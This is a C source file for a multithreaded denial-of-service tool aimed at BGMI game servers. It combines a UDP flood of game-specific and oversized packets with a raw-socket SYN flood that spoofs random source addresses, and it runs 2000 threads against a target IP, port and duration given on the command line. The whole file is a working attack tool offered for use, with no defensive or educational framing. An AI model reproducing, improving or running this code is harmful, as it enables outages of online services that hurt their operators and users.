// bgmi_advanced.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/ip_icmp.h>

#define THREADS 2000
#define MAX_PKT 4096

struct attack_params {
    char ip[16];
    int port;
    int duration;
    int method;  // 1=UDP, 2=TCP, 3=ICMP, 4=Game
};

// BGMI game server ports
int game_ports[] = {8080, 8081, 8082, 8083, 8084, 8085};

// Game-specific packet (reverse engineered from BGMI traffic)
unsigned char bgmi_packet[] = {
    0x13, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
    0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x00
};

void* game_attack(void* arg) {
    struct attack_params* params = (struct attack_params*)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(params->port);
    inet_pton(AF_INET, params->ip, &target.sin_addr);
    
    // Socket buffer optimization
    int buffer = 1024 * 1024 * 10;  // 10MB buffer
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buffer, sizeof(buffer));
    
    time_t end = time(NULL) + params->duration;
    
    while (time(NULL) < end) {
        // Send game-specific packet
        for (int i = 0; i < 100; i++) {
            sendto(sock, bgmi_packet, sizeof(bgmi_packet), 0,
                   (struct sockaddr*)&target, sizeof(target));
        }
        
        // Send large UDP packets
        unsigned char* big = malloc(MAX_PKT);
        memset(big, 0xff, MAX_PKT);
        sendto(sock, big, MAX_PKT, 0, (struct sockaddr*)&target, sizeof(target));
        free(big);
    }
    
    close(sock);
    return NULL;
}

// SYN flood with random source IP
void* syn_flood_advanced(void* arg) {
    struct attack_params* params = (struct attack_params*)arg;
    
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("Raw socket failed - need root");
        return NULL;
    }
    
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(params->port);
    inet_pton(AF_INET, params->ip, &target.sin_addr);
    
    char packet[4096];
    struct iphdr* ip = (struct iphdr*)packet;
    struct tcphdr* tcp = (struct tcphdr*)(packet + sizeof(struct iphdr));
    
    time_t end = time(NULL) + params->duration;
    
    while (time(NULL) < end) {
        // Random source IP
        ip->saddr = rand() | (rand() << 16);
        ip->daddr = target.sin_addr.s_addr;
        ip->version = 4;
        ip->ihl = 5;
        ip->tos = 0;
        ip->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
        ip->id = htons(rand() % 65535);
        ip->frag_off = 0;
        ip->ttl = 64;
        ip->protocol = IPPROTO_TCP;
        ip->check = 0;  // Kernel will calculate
        
        tcp->source = htons(rand() % 65535);
        tcp->dest = htons(params->port);
        tcp->seq = rand();
        tcp->ack_seq = 0;
        tcp->doff = 5;
        tcp->syn = 1;
        tcp->window = htons(65535);
        tcp->check = 0;
        
        sendto(sock, packet, ntohs(ip->tot_len), 0,
               (struct sockaddr*)&target, sizeof(target));
    }
    
    close(sock);
    return NULL;
}

int main(int argc, char* argv[]) {
    if (argc != 4) {
        printf("Usage: sudo ./attack <IP> <PORT> <TIME>\n");
        printf("Example: sudo ./attack 203.0.113.45 8080 60\n");
        return 1;
    }
    
    // Check root (required for raw sockets)
    if (geteuid() != 0) {
        printf("Error: Must run as root (sudo)\n");
        return 1;
    }
    
    struct attack_params params;
    strcpy(params.ip, argv[1]);
    params.port = atoi(argv[2]);
    params.duration = atoi(argv[3]);
    
    printf("\n╔═══════════════════════════════════════╗\n");
    printf("║     BGMI DDoS Attack - Advanced      ║\n");
    printf("╠═══════════════════════════════════════╣\n");
    printf("║ Target: %s:%d                  \n", params.ip, params.port);
    printf("║ Duration: %d seconds                  \n", params.duration);
    printf("║ Threads: %d                           \n", THREADS);
    printf("╚═══════════════════════════════════════╝\n\n");
    
    pthread_t threads[THREADS];
    
    // Launch mixed attacks
    for (int i = 0; i < THREADS; i++) {
        if (i % 3 == 0) {
            pthread_create(&threads[i], NULL, game_attack, &params);
        } else if (i % 3 == 1) {
            pthread_create(&threads[i], NULL, syn_flood_advanced, &params);
        } else {
            // UDP flood
            pthread_create(&threads[i], NULL, game_attack, &params);
        }
    }
    
    printf("[⚡] Attack Running...\n");
    sleep(params.duration);
    
    printf("\n[✓] Attack Complete!\n");
    return 0;
}